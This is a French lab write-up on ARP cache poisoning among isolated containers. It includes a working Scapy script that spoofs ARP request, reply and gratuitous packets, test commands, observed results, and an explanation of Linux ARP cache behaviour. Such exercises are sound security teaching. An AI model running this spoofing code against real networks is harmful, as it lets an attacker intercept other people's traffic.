# Exercice 1 · ARP cache poisoning, puis MITM

## Task 1 : la variante A (request) à fond ; B (reply) et C(gratuitous ARP) : essayez et notez ce que vous, observez



### Adresses du labo (relevées avec `ip addr`)

| Rôle            | Conteneur       | IP          | MAC                 |
|-----------------|-----------------|-------------|---------------------|
| A — victime     | `A-10.9.0.5`    | 10.9.0.5    | `3e:0c:73:b4:22:ac` |
| B — victime     | `B-10.9.0.6`    | 10.9.0.6    | `16:0f:f1:26:ae:54` |
| M — attaquant   | `M-10.9.0.105`  | 10.9.0.105  | `À COMPLÉTER`       |

**But :** empoisonner le cache de A pour que `10.9.0.6` (IP de B) pointe vers la MAC de M.
**Réussi quand :** `arp -n` sur A affiche la MAC de M en face de 10.9.0.6.

## État "avant" (cache sain)

- Sur A : `10.9.0.6 → 16:0f:f1:26:ae:54` (vraie MAC de B) ✅ capture
- Sur B : `10.9.0.5 → 3e:0c:73:b4:22:ac` (vraie MAC de A)

## Script d'attaque (sur M) — `poison.py`

```python
#!/usr/bin/env python3
import sys
from scapy.all import *

IP_A, MAC_A = "10.9.0.5", "3e:0c:73:b4:22:ac"
IP_B, MAC_B = "10.9.0.6", "16:0f:f1:26:ae:54"
IP_M, MAC_M = "10.9.0.105", "XX:XX:XX:XX:XX:XX"   # TA MAC

mode = sys.argv[1] if len(sys.argv) > 1 else "request"

if mode == "request":       # Variante A
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=1, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "reply":       # Variante B
    eth = Ether(dst=MAC_A, src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_A, hwdst=MAC_A)
elif mode == "gratuitous":  # Variante C
    eth = Ether(dst="ff:ff:ff:ff:ff:ff", src=MAC_M)
    arp = ARP(op=2, psrc=IP_B, hwsrc=MAC_M, pdst=IP_B, hwdst="ff:ff:ff:ff:ff:ff")

sendp(eth/arp)
print(f"[+] Paquet '{mode}' envoyé : 10.9.0.6 = {MAC_M}")
```

Usage (root dans M) : `python3 poison.py request` | `reply` | `gratuitous`

## Protocole de test (chaque variante × 2 situations)

Pour chaque variante, tester les deux cas et noter le résultat avec `arp -n` sur A.

| Préparation sur A                     | Situation                  |
|---------------------------------------|----------------------------|
| `arp -d 10.9.0.6`                     | Cas 1 : A ne connaît pas B |
| `ping -c1 10.9.0.6`                   | Cas 2 : A connaît déjà B   |

## Résultats observés

| Variante        | Cas 1 (pas d'entrée) | Cas 2 (entrée existante) |
|-----------------|----------------------|--------------------------|
| A — request     | ✅ entrée créée → M   | ✅ entrée écrasée → M     |
| B — reply       | ❌ ignorée            | ✅ entrée écrasée → M     |
| C — gratuitous  | ❌ ignorée            | ✅ entrée écrasée → M     |


```bash
# CAS 1 — A ne connaît pas B
# sur A :
arp -d 10.9.0.6 ; arp -n        # plus d'entrée pour 10.9.0.6
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # l'entrée a-t-elle été créée ? (normalement NON)

# CAS 2 — A connaît déjà B
# sur A :
arp -d 10.9.0.6 ; ping -c1 10.9.0.6 ; arp -n   # vraie MAC de B présente
# sur M :
python3 poison.py reply          # (puis gratuitous)
# sur A :
arp -n                           # écrasée vers MAC_M ? (normalement OUI)
```

## Explication (point d'examen)

Une **request** adressée à A pousse A à mémoriser l'expéditeur (il va devoir lui
répondre) → elle **crée** l'entrée. Une **reply** non sollicitée est traitée avec
méfiance (`arp_accept=0`) : Linux **met à jour** une entrée existante mais **n'en
crée pas** → elle ne marche que si A connaissait déjà B. D'où : la request est
l'arme fiable, la reply/gratuitous dépendent de l'état du cache.

## Pilier CIA menacé
Confidentialité (on se met en position d'écouter le trafic) → mène au MITM (Task 2).



<img width="1896" height="917" alt="image" src="https://github.com/user-attachments/assets/b32f0439-77a6-46b6-b71e-839913df01cc" />
<img width="1920" height="1200" alt="image" src="https://github.com/user-attachments/assets/feaaa013-ac4f-4db3-aa11-a50ba8694a00" />

<img width="1917" height="971" alt="image" src="https://github.com/user-attachments/assets/3bdba884-2ff1-4460-a140-09c13066c771" />
<img width="1826" height="906" alt="image" src="https://github.com/user-attachments/assets/4b2dd131-aba4-4a71-802c-a74860de91fb" />
